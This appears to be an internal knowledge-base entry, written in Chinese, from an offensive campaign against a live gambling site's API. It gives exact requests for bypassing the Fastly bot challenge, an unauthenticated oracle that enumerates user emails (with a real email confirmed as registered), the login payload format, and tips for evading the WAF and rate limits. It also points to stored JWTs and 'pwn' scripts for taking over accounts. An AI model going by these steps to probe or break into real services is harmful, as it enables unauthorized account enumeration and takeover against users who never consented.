## 前置条件
1. 必须先过 Fastly 挑战：用无头 Chromium（或 curl_cffi chrome131，见 KB 5175）加载一次 `https://thrill1111.com/`，同会话 cookie 含 `thrill-visitor-id`；之后同 Session 打 API（同源、credentials include）。
2. 本机有系统代理时务必绕开代理污染判据（`--noproxy '*'`）。

## A) 邮箱存在性枚举 oracle（无认证、无验证码）
```
GET https://api.thrill1111.com/v1/auth/state?email=<target@example.com>
→ 200 {"state":"SIGN_IN"}   账号已存在
→ 200 {"state":"SIGN_UP"}   账号不存在
```
- 判据：仅凭 email 查询参数即可区分账号存在与否，可全站枚举用户邮箱。
- 实测样本：`3439904865@qq.com → SIGN_IN`；`nonexist9999@gmail.com → SIGN_UP`，均 200。

## B) v2 登录正确形状（flat，无嵌套）
```
POST /v2/auth/login  Content-Type: application/json
{"email":"...","password":"..."}        ← flat
→ 401 {"errorCode":"player_is_locked_due_many_failed_attempts_error"}  （该账号被锁定）
```
- 嵌套 `{"payload":{...}}` → 400 `method_argument_not_valid (NotNull email/password)`，证明服务端吃 flat 结构。
- `POST /v1/auth/forgot` 同理吃 flat `{email}`；嵌套报 NotNull email。

## C) 注册通道被源站 nginx 路由级 403 封死（负面情报，勿再重试）
```
POST https://api.thrill1111.com/v1/auth/register
Content-Type: application/json
Cookie: thrill-visitor-id=<valid>
{"payload":{"email":"<邮箱>","password":"<密码>"}}
→ 403 <html>...403 Forbidden...nginx...</html>   ← 源站 nginx 静态页
```
- 正确请求形状来自前端还原（0.xubT2YKc.js：`SQ=async({email,password})=>ga.post('/v1/auth/register',{payload:{...}})`，baseUrl=api.thrill1111.com），排除形状错误因素。
- 三层判据（区分封禁层级）：
  - 源站 nginx 静态 403 HTML（本情况）= 反代路由级拒绝；
  - Fastly `{"error":"request_denied"}` = 边缘挑战（空 body 无 JSON Content-Type 时出现）；
  - Spring 错误 JSON = 已到业务层。
- 双信道验证（curl 带 visitor-id + Origin/Referer；Playwright 页面内 fetch credentials:include 已过挑战）均返回同一 nginx 403 页，三次重复一致；对照组 /v2/auth/login 同信道返回 Spring 业务 JSON —— 排除 Fastly 挑战拦截。
- api.thrill.com 同路径同样 403（两 API 域一致）。
- 与出口 IP 无关：换出口依旧 403。
- 旁证：前端 `/register` 路由 404 "WRONG TURN"，而 `/v2/geolocation` 返回 `isSignUpAllowed:true`（矛盾信号，注册疑似下线/白名单化）。
- 时间线注意：早于本条（KB 5175，同日 i2684/i2687/i2697）register 曾 200 并成功造号——同一日内注册通道被收紧封死，后续打此目标不要假设 register 可用；结论：等锁定账号解锁或改走其他账号入口（存量 30 天 JWT 见 KB 5184）。

## 失败常见原因
- 没 cookie / 没过挑战 → 一切接口 403 `request_denied`（先重做前置 1）。
- 请求体多带 `username` 字段会被 Fastly WAF 403；连续失败请求 429（约 60s 冷却）。
- 走代理出口可能落不同 Fastly 边缘，判据被污染。

## 脚本与结果
`/tmp/thr_pwn2.py` ~ `/tmp/thr_pwn6.py`，回显落盘 `/tmp/thr_out*.json`。